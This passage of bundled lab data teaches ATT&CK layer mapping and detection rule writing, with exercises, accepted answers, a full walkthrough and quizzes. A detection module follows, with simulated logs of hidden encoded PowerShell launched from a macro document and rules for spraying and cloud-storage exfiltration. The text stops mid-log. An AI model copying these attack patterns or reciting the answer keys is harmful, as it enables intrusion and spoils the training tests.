Seen in four attacks on members this year.",gradient:{colors:["#ffffffff","#ff6666ff"],minValue:0,maxValue:1},legend:[{label:"seen in an attack on a member",color:"#ff6666"}],techniques:[["T1566.001",1,"3 of 4 members"],["T1204.002",1,"3 of 4 members"],["T1059.001",1,"3 of 4 members"],["T1053.005",1,"2 of 4 members"],["T1547.001",1,"1 of 4 members"],["T1021.001",1,"2 of 4 members"],["T1110.003",1,"1 of 4 members"],["T1133",1,"1 of 4 members"],["T1078",1,"2 of 4 members"],["T1087.001",1,"2 of 4 members"],["T1083",1,"2 of 4 members"],["T1105",1,"3 of 4 members"],["T1071.001",1,"3 of 4 members"],["T1560.001",1,"2 of 4 members"],["T1567.002",1,"2 of 4 members"],["T1486",1,"3 of 4 members"],["T1490",1,"2 of 4 members"],["T1685",1,"2 of 4 members"]]},{path:"~/layers/martin-2025.json",text:`{
    "name": "Martin 2025",
    "versions": {"attack": "17", "navigator": "5.1.0", "layer": "4.5"},
    "domain": "enterprise-attack",
    "description": "What I would like to notice. Martin, June 2025",
    "techniques": [
        {"techniqueID": "T1059.001", "score": 1, "comment": "done"},
        {"techniqueID": "T1486", "score": 1, "comment": "done"},
        {"techniqueID": "T1070.001", "score": 1, "comment": "somebody clears the event log"},
        {"techniqueID": "T1547.001", "score": 1, "comment": "planned"}
    ],
    "gradient": {"colors": ["#ffffffff", "#66b1ffff"], "minValue": 0, "maxValue": 1},
    "legendItems": []
}
`}]}},risk:{dossier:{title:"Decisions",judge:"Your decision",empty:"Choose a question.",items:[{id:"next",name:"What do we collect next?",sub:"Money for one new source of data",tabs:[{t:"The gaps",body:`These ways of attack were seen at other carriers, and we have no alarm for them:

- T1071.001 Web Protocols
- T1078 Valid Accounts
- T1083 File and Directory Discovery
- T1087.001 Local Account
- T1105 Ingress Tool Transfer
- T1133 External Remote Services
- T1204.002 Malicious File
- T1490 Inhibit System Recovery
- T1547.001 Registry Run Keys
- T1560.001 Archive via Utility
- T1567.002 Exfiltration to Cloud Storage
- T1685 Disable or Modify Tools`},{t:"Offers",kind:"table",head:["Source","What it shows","Gaps it can help with"],rows:[["Starts of programs on all laptops, with the command line","Who started what","T1083, T1087.001, T1105, T1204.002, T1490, T1547.001, T1560.001, T1685"],["Camera at the gate","Who comes in","none of them"],["Log of the web proxy","Which computer talks to whom","T1071.001, T1105, T1567.002"],["Second internet line","Nothing","none of them"]]}],ask:[{id:"d",label:"What do we take first?",options:["Camera at the gate","Starts of programs on all laptops, with the command line","Log of the web proxy","Second internet line"],want:["Starts of programs on all laptops, with the command line"],yes:"One source of data, eight of twelve gaps. And Windows has it built in: it only has to be switched on and collected.",no:"Count the last column. Which source helps with the most gaps?"}]},{id:"letter",name:"The sentence for Northgate",sub:"What may we write?",tabs:[{t:"Drafts",body:`A: "Harbourline is protected against all attacks on carriers."

B: "Of the 18 ways of attack that were seen at carriers, we have alarms for 6 today, one of them only on the servers. We tested them on 12 November. For 8 more we are now collecting the data."

C: "We cover 33 per cent of ATT&CK."

D: "We cannot answer this question for reasons of security."`}],ask:[{id:"d",label:"Which draft do we send?",options:["Draft A","Draft B","Draft C","Draft D"],want:["Draft B"],yes:"It has a number, a basis, a limit, a date and a plan. Whoever writes like this is believed.",no:{"Draft C":"6 of 18 is a third of this list, not of ATT&CK. The whole matrix has more than 700 techniques and sub-techniques.",any:"Would you believe this sentence, if you were Northgate?"}}]},{id:"green",name:"One field, one alarm",sub:"T1021.001 is coloured",tabs:[{t:"The field",body:"Our alarm for Remote Desktop runs only on the four servers. The 24 laptops have none. On the map, the field T1021.001 has the same colour as all others."}],ask:[{id:"d",label:"How do you deal with it?",options:["Take the colour away, because it is not complete","Leave it, nobody will ask","A comment in the field, or a lower score, so that everybody sees the limit"],want:["A comment in the field, or a lower score, so that everybody sees the limit"],yes:"Many teams use scores from 0 to 100, or 0 to 3, for exactly this reason.",no:"The alarm is there, and it has a limit. How can a map show both?"}]}]}}},checks:[{id:"threat",title:"Open the layer of the harbour association, `~/layers/carriers.json`, in the **Coverage Map**",type:"simulated_state",condition:"chart.opened == carriers.json",see:{t:"Layers",id:"s-layers"},near:[{k:"if",cond:"chart.new",html:"This is an empty layer. Press the plus beside the tabs, and open the file of the association."}],hints:["The Coverage Map is open on a new tab. There are three panels.","Open the panel <code>Open Existing Layer</code>.","Press <code>Open</code> beside <code>~/layers/carriers.json</code>."],learnHtml:"The harbour association has done good work: it read the reports of four members and coloured every way of attack that was used. Put this sheet on the map first. It answers the question what you have to expect.",answer:{steps:["Press <code>Open</code> beside <code>~/layers/carriers.json</code>."]},titleHtml:"Open the layer of the harbour association, <code>~/layers/carriers.json</code>, in the <strong>Coverage Map</strong>"},{id:"many",title:"How many techniques were seen in the attacks on carriers?",type:"answer_submitted",prompt:"Number",accept:["18","eighteen"],see:{t:"The file behind it",id:"s-the-file-behind-it"},near:[{k:"ans",v:"9",html:"You have counted the visible fields only. Some sub-techniques are folded in. Count in the file."},{k:"prog",name:"jq"}],hints:["The list in the file is called <code>techniques</code>.","<code>jq &#39;.techniques | length&#39; ~/layers/carriers.json</code>","There are <strong>18</strong>."],learnHtml:"The coloured fields are spread over the whole matrix, and some of them are hidden below their parents. You could search for them with your eyes. But behind the picture is a file, and a file can be counted.",answer:{v:"18"},titleHtml:"How many techniques were seen in the attacks on carriers?"},{id:"who",title:"Hold the mouse over a coloured field, or read the file: how many of the four members have met T1105, Ingress Tool Transfer?",type:"answer_submitted",prompt:"Number",accept:["3","three","3 of 4","3 of 4 members"],see:{t:"Scores and colours",id:"s-scores-and-colours"},near:[{k:"prog",name:"jq"}],hints:["T1105 is called Ingress Tool Transfer. It stands in the column Command and Control.","Hold the mouse over it, or ask the file: <code>jq &#39;.techniques[] | select(.techniqueID == &quot;T1105&quot;)&#39; ~/layers/carriers.json</code>","<strong>3</strong> of 4 members."],learnHtml:"A colour says yes or no. The comment says why. The association has written into each field how many members met this way of attack. T1105 stands for loading a tool from outside. Fields with a comment have a yellow underline.",answer:{v:"3"},titleHtml:"Hold the mouse over a coloured field, or read the file: how many of the four members have met T1105, Ingress Tool Transfer?"},{id:"mine",title:"Now your own layer. Create a new one, and call it `ours`",type:"simulated_state",condition:"chart.name == ours",see:{t:"Layers",id:"s-layers"},near:[{k:"if",cond:"chart.new",html:"The layer is there. Now its name: <code>Layer settings</code>, the first button in the group layer controls."}],hints:["Press the plus beside the tabs, then <code>Create New Layer</code>, then <code>Enterprise</code>.","The first button of the layer controls, <code>Layer settings</code>, has the name.","Write <code>ours</code> into the field <code>Layer name</code>, and leave it with Tab or Enter."],learnHtml:"Now the other side: what would you notice yourselves? For this you make a second sheet. Its name matters, because soon there will be several of them open, and nobody remembers what &quot;layer1&quot; was.",answer:{steps:["Write <code>ours</code> into the field <code>Layer name</code>, and leave it with Tab or Enter."]},titleHtml:"Now your own layer. Create a new one, and call it <code>ours</code>"},{id:"score",title:"Give all eight techniques from `~/alarms/README` the score 1",type:"simulated_state",condition:'chart.name == ours && chart.ones == "T1021.001 T1046 T1053.005 T1059.001 T1110.003 T1136.001 T1486 T1566.001"',see:{t:"Scores and colours",id:"s-scores-and-colours"},near:[{k:"if",cond:"chart.name == carriers || chart.name ~ /Attacks/",html:"You are on the sheet of the association. Change to the tab <code>ours</code>."},{k:"if",cond:"chart.sel >= 1 && chart.scored == 0",html:"They are selected. Now the score: button <code>Scoring</code>, then 1."},{k:"if",cond:"chart.scored >= 1",html:"Some are missing, or one is too many. Compare with the eight numbers in the README."}],hints:["<code>cat ~/alarms/README</code> shows the eight numbers.","<code>Search &amp; Multiselect</code> is the first button on the left. Write a number, open the list <code>Techniques</code>, and press <code>select</code>. Then the next number.","When eight fields are selected, press <code>Scoring</code> in the group technique controls, write 1, and press <code>Apply</code>."],learnHtml:"Martin has written down eight alarms, each with its number. Select all eight, then give them the score 1 together. The search is the quickest way, because you do not have to look for the fields in the matrix.",answer:{steps:["When eight fields are selected, press <code>Scoring</code> in the group technique controls, write 1, and press <code>Apply</code>."]},titleHtml:"Give all eight techniques from <code>~/alarms/README</code> the score 1"},{id:"range",title:"The colours are made for scores from 0 to 100. Change the high value to 1, and look at your fields",type:"simulated_state",condition:"chart.name == ours && chart.max == 1 && chart.min == 0",see:{t:"Scores and colours",id:"s-scores-and-colours"},near:[{k:"if",cond:"chart.max == 100",html:"The high value is still 100."}],hints:["The button <code>Color setup</code> is in the group layer controls.","<code>Low value</code> stays 0. <code>High value</code> becomes 1.","Write 1 into <code>High value</code> and leave the field with Tab."],learnHtml:"Your fields look red, as if something were wrong. The reason: a new layer expects scores from 0 to 100, and 1 is very near to 0. Tell the map what your numbers mean.",answer:{steps:["Write 1 into <code>High value</code> and leave the field with Tab."]},titleHtml:"The colours are made for scores from 0 to 100. Change the high value to 1, and look at your fields"},{id:"limit",title:"One of the alarms has a limit. Write a comment with the word *servers* into this field",type:"simulated_state",condition:"chart.name == ours && noteLike(T1021.001, /server/i)",see:{t:"What a field does not say",id:"s-what-a-field-does-not-say"},near:[{k:"if",cond:"noteLike(T1021.001, /./)",html:"There is a comment. Write also that the alarm works only on the servers."}],hints:["Which line in the README has capital letters?","Select only T1021.001: first deselect all, then search for it. It is a sub-technique of Remote Services.","Press <code>Comment</code> in the group technique controls, write &quot;only on the servers&quot;, and press <code>Apply</code>."],learnHtml:"Read the README once more. One alarm does not work everywhere. If you say nothing, your map tells a lie, although every single field is right. A comment is enough to repair it.",answer:{steps:["Press <code>Comment</code> in the group technique controls, write &quot;only on the servers&quot;, and press <code>Apply</code>."]},titleHtml:"One of the alarms has a limit. Write a comment with the word <em>servers</em> into this field"},{id:"save",title:"Save the layer. Which version of ATT&CK does the file name, in `versions`?",detail:"`~/layers/ours.json`",type:"answer_submitted",prompt:"Number",accept:["20"],see:{t:"The file behind it",id:"s-the-file-behind-it"},near:[{k:"ans",v:"5.3.2",html:"This is the version of the program. Look at <code>attack</code>."},{k:"ans",v:"4.5",html:"This is the version of the file format. Look at <code>attack</code>."},{k:"prog",name:"jq"}],hints:["The button <code>Download layer as JSON</code> is in the group layer controls.","<code>jq .versions ~/layers/ours.json</code>","The entry <code>attack</code> says <strong>20</strong>."],learnHtml:"Save your sheet, so that others can use it. Then look into the file. It remembers with which version of ATT&amp;CK it was made. This one line saves somebody a lot of trouble in two years.",answer:{v:"20"},titleHtml:"Save the layer. Which version of ATT&amp;CK does the file name, in <code>versions</code>?",detailHtml:"<code>~/layers/ours.json</code>"},{id:"gaps",title:"Create a layer from both: all techniques that carriers have met and that you do *not* notice. Call it `gaps`",type:"simulated_state",condition:'chart.name == gaps && chart.ones == "T1071.001 T1078 T1083 T1087.001 T1105 T1133 T1204.002 T1490 T1547.001 T1560.001 T1567.002 T1685"',see:{t:"Two layers make a third one",id:"s-two-layers-make-a-third-one"},near:[{k:"if",cond:"chart.expr ~ /^b/",html:"Now it is the other way round: alarms without an attacker. Change the letters."},{k:"if",cond:"chart.name == gaps",html:"The name is right, but the fields are not. Which letter belongs to which layer?"}],hints:["Press the plus, and open the panel <code>Create Layer from Other Layers</code>.","You need: seen, and not noticed. In the lesson there is a table with expressions.","Name <code>gaps</code>, score expression <code>a and not b</code>, then <code>Create</code>. If your letters are different, use yours."],learnHtml:"Now put both sheets over each other. You want to see what remains when you take away everything that you notice. Look at the letters in the tabs: the sheet of the association is probably a, yours is b.",answer:{steps:["Name <code>gaps</code>, score expression <code>a and not b</code>, then <code>Create</code>.","If your letters are different, use yours."]},titleHtml:"Create a layer from both: all techniques that carriers have met and that you do <em>not</em> notice. Call it <code>gaps</code>"},{id:"jq",title:"Save it, and count with `jq`: how many gaps have the score 1?",detail:"`~/layers/gaps.json`",type:"answer_submitted",prompt:"Number",accept:["12","twelve"],see:{t:"The file behind it",id:"s-the-file-behind-it"},near:[{k:"ans",v:"20",html:"These are all entries, also those with the score 0. Use <code>select(.score == 1)</code>."},{k:"ans",v:"18",html:"This is the number of ways on the sheet of the association. Count the entries with the score 1 in gaps.json."},{k:"ans",v:"6",html:"These are the ones that you notice."},{k:"prog",name:"jq"}],hints:["Save the layer <code>gaps</code> first.","<code>jq &#39;[.techniques[] | select(.score == 1)] | length&#39; ~/layers/gaps.json</code>","<strong>12</strong> of the 18 ways would not be noticed today."],learnHtml:"How large is the hole? For the answer to Northgate you need a number. Watch out: the new layer also has entries with the score 0, for everything that you notice already.",answer:{v:"12"},titleHtml:"Save it, and count with <code>jq</code>: how many gaps have the score 1?",detailHtml:"<code>~/layers/gaps.json</code>"},{id:"old",title:"Martin has a layer from 2025, `martin-2025.json`. When you open it, one number is missing. What is its number today?",type:"answer_submitted",prompt:"T....",accept:["T1685.005"],see:{t:"The file behind it",id:"s-the-file-behind-it"},near:[{k:"ans",v:"T1070.001",html:"This is the old number. The library names the new one."},{k:"ans",v:"T1685",html:"This is the family, Disable or Modify Tools. Which of its sub-techniques?"}],hints:["Open <code>martin-2025.json</code> and read the message. Or compare the file with ATT&amp;CK yourself.","The missing number is T1070.001. Search for it in the Technique Library.","Clear Windows Event Logs is <strong>T1685.005</strong> today."],learnHtml:"Martin made a sheet a year ago with his wishes. When you open it, the program complains: one number does not exist any more. The wish behind it is still a good one, so find its new number.",answer:{v:"T1685.005"},titleHtml:"Martin has a layer from 2025, <code>martin-2025.json</code>. When you open it, one number is missing. What is its number today?"},{id:"next",title:"Which source of data closes the most gaps? And what does one coloured field mean? Answer the first and the last question in **Decisions**",type:"simulated_state",condition:"case.next == ok && case.green == ok",see:{t:"Two layers make a third one",id:"s-two-layers-make-a-third-one"},near:[{k:"if",cond:"case.next == ok",html:"The source is right. Now the last entry: one field, one alarm."},{k:"if",cond:"case.green == ok",html:"Good. Now the first entry: which source helps with the most gaps?"}],hints:["Open <code>Decisions</code>. The first entry has two tabs: the gaps and the offers.","Count in the table of offers how many of the twelve numbers each source helps with.","Starts of programs on all laptops, with the command line. And for the last entry: a comment in the field, or a lower score."],learnHtml:"Twelve gaps, and money for one thing. The map does not decide for you, but it asks the right question: which data would make most of these ways visible? And before you show the map to anybody, think about what one coloured field promises.",answer:{steps:["Starts of programs on all laptops, with the command line.","And for the last entry: a comment in the field, or a lower score."]},titleHtml:"Which source of data closes the most gaps? And what does one coloured field mean? Answer the first and the last question in <strong>Decisions</strong>"},{id:"letter",title:"Choose the sentence for Northgate Foods in **Decisions**",type:"simulated_state",condition:"case.letter == ok",see:{t:"What a field does not say",id:"s-what-a-field-does-not-say"},near:[{k:"if",cond:"case.letter == open",html:"Not this one. Imagine you are Northgate: would you believe it, and could you work with it?"}],hints:["Which draft has a number, a basis, a limit and a date?","6 of 18 is a third. But a third of what?","Send <code>Draft B</code>."],learnHtml:"Four drafts lie on the table. One promises everything, one says nothing, one uses a number in a wrong way, and one is honest. The security team of Northgate reads such letters every week. They know the difference.",answer:{steps:["Send <code>Draft B</code>."]},titleHtml:"Choose the sentence for Northgate Foods in <strong>Decisions</strong>"}],flags:[],quiz:[{id:"q1",prompt:"Layer `a` shows what attackers do, layer `b` shows what you notice. What does `a and not b` show?",options:["Everything that is in one of the two layers, but never in both of them","Alarms for attacks that nobody uses","Attacks that you notice","Attacks that you do not notice"],correct:3,explanation:"It has the score 1 where a has one and b has none. The other way round, `b and not a` shows alarms without a known attacker.",promptHtml:"Layer <code>a</code> shows what attackers do, layer <code>b</code> shows what you notice. What does <code>a and not b</code> show?",optionsHtml:["Everything that is in one of the two layers, but never in both of them","Alarms for attacks that nobody uses","Attacks that you notice","Attacks that you do not notice"],explHtml:"It has the score 1 where a has one and b has none. The other way round, <code>b and not a</code> shows alarms without a known attacker."},{id:"q2",prompt:"What is the difference between a technique with the score 0 and one without a score?",options:["There is none","A technique without a score is not in ATT&CK any more, so the map cannot colour it","0 means that the technique is harmless","0 says: I looked, and there is nothing. No score says: nobody has looked"],correct:3,explanation:"On the map, 0 gets a colour and no score gets none. That is useful: you see at once where nobody has looked yet.",promptHtml:"What is the difference between a technique with the score 0 and one without a score?",optionsHtml:["There is none","A technique without a score is not in ATT&amp;CK any more, so the map cannot colour it","0 means that the technique is harmless","0 says: I looked, and there is nothing. No score says: nobody has looked"],explHtml:"On the map, 0 gets a colour and no score gets none. That is useful: you see at once where nobody has looked yet."},{id:"q3",prompt:"A presentation shows a matrix in which every field is green. What do you think first?",options:["What does green mean here, and how was it tested?","They must have bought a very good product","This company is safe","The colours are switched off"],correct:0,explanation:"Green can mean a tested alarm, an untested rule, or a sentence in an advertisement. Without a legend, a map says nothing.",promptHtml:"A presentation shows a matrix in which every field is green. What do you think first?",optionsHtml:["What does green mean here, and how was it tested?","They must have bought a very good product","This company is safe","The colours are switched off"],explHtml:"Green can mean a tested alarm, an untested rule, or a sentence in an advertisement. Without a legend, a map says nothing."},{id:"q4",prompt:"You have money for one new source of data. How do you choose with the map?",options:["I take the one that is the newest, because attackers do not know it yet and cannot avoid it","I take the one that has the longest name in ATT&CK","I take the one for the tactic at the far left","I take the one that helps with the most gaps that attackers really use"],correct:3,explanation:"First the ways that were really seen, then the source that makes most of them visible.",promptHtml:"You have money for one new source of data. How do you choose with the map?",optionsHtml:["I take the one that is the newest, because attackers do not know it yet and cannot avoid it","I take the one that has the longest name in ATT&amp;CK","I take the one for the tactic at the far left","I take the one that helps with the most gaps that attackers really use"],explHtml:"First the ways that were really seen, then the source that makes most of them visible."},{id:"q5",prompt:"You open a layer from last year, and two techniques are missing. Why?",options:["They are only shown to paying customers","Their numbers were replaced in a newer version of ATT&CK","Nobody uses these techniques any more, so MITRE has deleted them","The file is broken"],correct:1,explanation:"A layer remembers with which version it was made. Look up the old numbers and add the new ones. The real Navigator has an assistant for that.",promptHtml:"You open a layer from last year, and two techniques are missing. Why?",optionsHtml:["They are only shown to paying customers","Their numbers were replaced in a newer version of ATT&amp;CK","Nobody uses these techniques any more, so MITRE has deleted them","The file is broken"],explHtml:"A layer remembers with which version it was made. Look up the old numbers and add the new ones. The real Navigator has an assistant for that."}],groups:[{title:"Their sheet",checks:["threat","many","who"]},{title:"Our sheet",checks:["mine","score","range","limit","save"]},{title:"One over the other",checks:["gaps","jq","old"]},{title:"What we say about it",checks:["next","letter"]}],walk:`<ol>
<li>Coverage Map, <code>Open Existing Layer</code>, carriers.json.</li>
<li><code>jq &#39;.techniques | length&#39; ~/layers/carriers.json</code>: 18.</li>
<li>T1105 has the comment &quot;3 of 4 members&quot;.</li>
<li>New tab, <code>Create New Layer</code>, Enterprise. Layer settings: name <code>ours</code>.</li>
<li>Search &amp; Multiselect: search each number and press select. Then Scoring: 1.</li>
<li>Color setup: high value 1.</li>
<li>Select T1021.001, Comment: only on the servers.</li>
<li>Download layer as JSON. <code>jq .versions ~/layers/ours.json</code>: attack 20.</li>
<li>New tab, <code>Create Layer from Other Layers</code>: name <code>gaps</code>, expression <code>a and not b</code>.</li>
<li>Download. <code>jq &#39;[.techniques[] | select(.score == 1)] | length&#39; ~/layers/gaps.json</code>: 12.</li>
<li>Open martin-2025.json: T1070.001 is missing. In the library: T1685.005.</li>
<li>Decisions: starts of programs with the command line. And a comment in the field.</li>
<li>Draft B.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What a layer is, and what scores, colours and comments mean</li>
<li>How to put two layers over each other and find the holes</li>
<li>How to work with layer files and jq</li>
<li>Which sentence such a map allows, and which it does not</li>
</ul>
<h2 id="s-layers">Layers</h2>
<p>The ATT&amp;CK matrix is always the same. What you know about it is not. A <strong>layer</strong> is your own transparent sheet on top of the matrix: some fields get a <strong>score</strong>, a colour or a comment. One layer can say &quot;these ways were seen&quot;, another one &quot;this we notice&quot;.</p>
<p>Many teams use a free tool of MITRE for this, the <strong>ATT&amp;CK Navigator</strong>. It runs in the browser. The Coverage Map of this lab works in the same way: the same tabs, the same three groups of controls, the same score expressions, and the same file format. What you learn here, you find again there. We left out some things: the other two matrices, export as Excel or picture, links and metadata, and the assistant for old layers.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Part</th>
<th>What you do with it</th>
</tr>
</thead>
<tbody><tr>
<td>Tabs at the top</td>
<td>Every open layer has a tab and a letter: a, b, c. The plus opens a new tab</td>
</tr>
<tr>
<td>Selection controls</td>
<td>Search, select many at once, deselect</td>
</tr>
<tr>
<td>Layer controls</td>
<td>Settings (name), download as JSON, filters, sorting, color setup, sub-techniques</td>
</tr>
<tr>
<td>Technique controls</td>
<td>For the selected fields: switch off, background color, scoring, comment, clear</td>
</tr>
<tr>
<td>Legend</td>
<td>At the bottom right: what does each colour mean?</td>
</tr>
</tbody></table></div>
<p>You select a field with a click. With Ctrl or Shift you add more. The small bar at the right side of a field opens its sub-techniques. A dark number there means: some of them have a mark.</p>
<h2 id="s-scores-and-colours">Scores and colours</h2>
<p>A score is only a number. <strong>You decide what it means</strong>, and you must write it down. Usual choices:</p>
<ul>
<li><strong>0 or 1:</strong> no, yes.</li>
<li><strong>0 to 3:</strong> nothing, data only, an alarm, a tested alarm.</li>
<li><strong>0 to 100:</strong> how sure you are to notice it.</li>
</ul>
<p>The <strong>Color setup</strong> turns the score into a colour, between a low and a high value. A new layer expects 0 to 100. If you use only 0 and 1, change the high value to 1. Otherwise 1 has nearly the same colour as 0.</p>
<p><strong>0 is not the same as empty.</strong> 0 says: we looked, and there is nothing. Empty says: nobody has looked.</p>
<h2 id="s-two-layers-make-a-third-one">Two layers make a third one</h2>
<p>Now the best part. Open a new tab, <em>Create Layer from Other Layers</em>, and write a <strong>score expression</strong> with the letters of the layers:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Expression</th>
<th>Result, with a = seen, b = noticed</th>
</tr>
</thead>
<tbody><tr>
<td><code>a and b</code></td>
<td>Seen, and we notice it</td>
</tr>
<tr>
<td><code>a and not b</code></td>
<td>Seen, and we do <strong>not</strong> notice it: the gaps</td>
</tr>
<tr>
<td><code>b and not a</code></td>
<td>We notice it, but nobody has seen it here</td>
</tr>
<tr>
<td><code>a + b</code></td>
<td>2 where both have a mark</td>
</tr>
<tr>
<td><code>(a + b) / 2</code></td>
<td>The average</td>
</tr>
<tr>
<td><code>a &gt; 50 ? 1 : 0</code></td>
<td>1 where a is larger than 50, otherwise 0</td>
</tr>
</tbody></table></div>
<p>A gap is no reason for panic. It tells you where to look next. Begin with the gaps that attackers near you really use, and ask which <strong>source of data</strong> helps with the most of them.</p>
<h2 id="s-the-file-behind-it">The file behind it</h2>
<p><em>Download layer as JSON</em> writes the layer as a file. Here it goes into <code>~/layers</code>. You can read it, compare it, and make it with a script:</p>
<pre><code>{
    &quot;name&quot;: &quot;ours&quot;,
    &quot;versions&quot;: { &quot;attack&quot;: &quot;20&quot;, &quot;navigator&quot;: &quot;5.3.2&quot;, &quot;layer&quot;: &quot;4.5&quot; },
    &quot;domain&quot;: &quot;enterprise-attack&quot;,
    &quot;techniques&quot;: [
        { &quot;techniqueID&quot;: &quot;T1486&quot;, &quot;score&quot;: 1, &quot;comment&quot;: &quot;&quot;, &quot;enabled&quot;: true }
    ]
}
</code></pre>
<pre><code>jq &#39;.versions.attack&#39; FILE                                      with which ATT&amp;CK was it made?
jq &#39;.techniques | length&#39; FILE                                  how many entries?
jq &#39;[.techniques[] | select(.score == 1)] | length&#39; FILE        how many with the score 1?
jq -r &#39;.techniques[] | select(.comment != &quot;&quot;) | &quot;\\(.techniqueID) \\(.comment)&quot;&#39; FILE
</code></pre>
<p>A layer from <code>a and not b</code> also has entries with the score 0. So count with <code>select</code>, not with <code>length</code>.</p>
<p><strong>Old layers.</strong> If a number was replaced since then, the field is missing after opening. The program tells you which one. Look it up in the library and add the new number.</p>
<h2 id="s-what-a-field-does-not-say">What a field does not say</h2>
<p>A coloured field means: there is at least <strong>one</strong> alarm for <strong>one</strong> way of doing it, on <strong>some</strong> computers. It does not mean &quot;protected&quot;. Three questions for every field:</p>
<ol>
<li>Was the alarm <strong>tested</strong>, and when?</li>
<li><strong>Where</strong> does it work: on all computers, or only on the servers?</li>
<li><strong>How many</strong> ways are there to do the same thing? PowerShell has dozens of them.</li>
</ol>
<p>So never write &quot;we cover 33 per cent of ATT&amp;CK&quot;. Write: of <em>these</em> 18 ways that were seen <em>here</em>, we have alarms for 6, tested on this day, with this limit. MITRE itself warns that covering all techniques does not guarantee protection.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://mitre-attack.github.io/attack-navigator/" target="_blank" rel="noopener noreferrer">ATT&amp;CK Navigator, the real tool</a></li>
<li><a href="https://github.com/mitre-attack/attack-navigator/blob/master/USAGE.md" target="_blank" rel="noopener noreferrer">ATT&amp;CK Navigator on GitHub: how to use it</a></li>
<li><a href="https://github.com/mitre-attack/attack-navigator/tree/master/layers" target="_blank" rel="noopener noreferrer">Layer file format</a></li>
</ul>
`,module:"24-frameworks"},{schema_version:1,id:"06-d3fend-detections",title:"D3FEND and good alarms",summary:"You know the ways of the attackers. Now learn the words for the ways of the defenders, and build three alarms yourself. An alarm has to find the attack, and it must not wake up Martin for every normal working day.",track:"core",difficulty:"intermediate",estimated_minutes:60,tags:["d3fend","detection","sigma","false positives","threshold","alarms","tuning"],objectives:["Sort defences into the seven tactics of D3FEND","Go from an attack to the defences that touch the same thing","Write a detection rule and test it on data","Remove false alarms without losing the attack","Count over time instead of looking at single lines"],standards:{mitre_attack:["T1059.001","T1110.003","T1567.002"],nist:["CSWP 29"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["risk","frames"],apps:["bench","shield","lanes","terminal","dossier","guide"],open:["shield"],banner:!1,notify:{title:"214 alarms before lunch",body:"Martin: I have built an alarm for PowerShell. It works! It has called me 214 times today. The attack was number 97, I think. Can we do this better? Paige says there is a list for defenders as well, D3FEND.",icon:"bench"},frames:{resume:{ps:{rule:{id:"ps",where:[["command","contains","-enc"]],not:[["parent","is","tideagent.exe"]]}},spray:{rule:{id:"spray",where:[["result","is","fail"]],group:{by:"address",of:"user",n:6,mins:10}}},out:{rule:{id:"out",where:[["host","is","box.cloudstore.example"],["method","is","PUT"]],not:[["user","is","backup"],["agent","starts with","Tidebrowser"]]}}},lanes:[{id:"d3",title:"What we do",lead:"Ten measures of Harbourline. Put each one into the tactic of D3FEND to which it belongs.",cols:[{id:"Model",t:"Model",sub:"Know what you have"},{id:"Harden",t:"Harden",sub:"Make it harder"},{id:"Detect",t:"Detect",sub:"Notice it"},{id:"Isolate",t:"Isolate",sub:"Keep apart"},{id:"Deceive",t:"Deceive",sub:"Lay a trap"},{id:"Evict",t:"Evict",sub:"Throw him out"},{id:"Restore",t:"Restore",sub:"Bring it back"}],count:!1,cards:[{id:"list",t:"List of all computers and who uses them",want:"Model",no:"It stops nobody. It tells you what is there."},{id:"mfa",t:"Second proof at the sign-in",want:"Harden",no:"It is there before the attack, and makes it harder."},{id:"patch",t:"Updates every month",want:"Harden",no:"A closed hole is harder to use. This happens before an attack."},{id:"log",t:"Alarm for many failed sign-ins",want:"Detect",no:"It does not stop anything. It calls you."},{id:"vlan",t:"The cranes have a network of their own",want:"Isolate",no:"A wall between two parts: what happens here does not reach over there."},{id:"allowl",t:"Only programs from a list may start",want:["Isolate","Harden"],no:"In D3FEND, allowing and denying programs belongs to a wall around them."},{id:"fake",t:"A file salaries-2026.xlsx that nobody needs, with an alarm on it",want:"Deceive",no:"Nobody has a good reason to open it. What is it, then?"},{id:"lock",t:"Lock the account of Paige and end her sessions",want:"Evict",no:"Somebody sits inside with her name. Now he is thrown out."},{id:"kill",t:"End the program tidesvc.exe and delete it",want:"Evict",no:"The attacker is inside with this program. What happens to him now?"},{id:"back",t:"Bring back the files from the backup",want:"Restore",no:"The attack is over. What do you do with the damage?"}]}],bench:{cases:[{id:"ps",title:"Hidden PowerShell",tab:"1 PowerShell",tag:"T1059.001",file:"~/rules/hidden-powershell.yml",logsource:["category: process_creation","product: windows"],when:"one working day",lead:`Two documents with macros started PowerShell today, with an encoded command. Write a rule that finds both, and nothing else.

Tide Agent is our own program for updates. It is allowed to do what it does.`,fields:["program","command","parent","user","computer"],show:["time","computer","user","parent","program","command"],max:0,refuse:[{in:"where",field:["user","computer"],text:"It names the user or the computer of this one attack. Tomorrow he sits at another laptop. Describe what he does, not where."},{in:"not",field:["user","computer"],text:"A whole person or computer gets an exception. Whoever takes over this account becomes invisible for the alarm. Which program starts the harmless ones?"},{in:"not",field:["command"],text:"The attacker writes his own command, so he can write this into it as well. Which program starts the harmless ones? That is harder to imitate."}],events:[{time:"07:02:11",computer:"WS-02",user:"lily",parent:"explorer.exe",program:"mailbox.exe",command:"mailbox.exe"},{time:"07:15:40",computer:"WS-12",user:"martin",parent:"tideagent.exe",program:"powershell.exe",command:"powershell.exe -NoProfile -EncodedCommand RwBlAHQALQBIAG8AdABGAGkAeAA="},{time:"07:16:02",computer:"WS-02",user:"lily",parent:"tideagent.exe",program:"powershell.exe",command:"powershell.exe -NoProfile -EncodedCommand RwBlAHQALQBIAG8AdABGAGkAeAA="},{time:"07:16:09",computer:"WS-07",user:"owen",parent:"tideagent.exe",program:"powershell.exe",command:"powershell.exe -NoProfile -EncodedCommand RwBlAHQALQBIAG8AdABGAGkAeAA="},{time:"07:40:25",computer:"WS-07",user:"owen",parent:"explorer.exe",program:"tidebrowser.exe",command:"tidebrowser.exe"},{time:"08:01:13",computer:"SRV-1",user:"martin",parent:"services.exe",program:"powershell.exe",command:"powershell.exe -File C:\\Scripts\\backup.ps1"},{time:"08:12:50",computer:"WS-09",user:"tyler",parent:"mailbox.exe",program:"docwriter.exe",command:"docwriter.exe C:\\Users\\tyler\\Downloads\\offer-0812.docm"},{time:"08:12:58",computer:"WS-09",user:"tyler",parent:"docwriter.exe",program:"powershell.exe",command:"powershell.exe -w hidden -enc 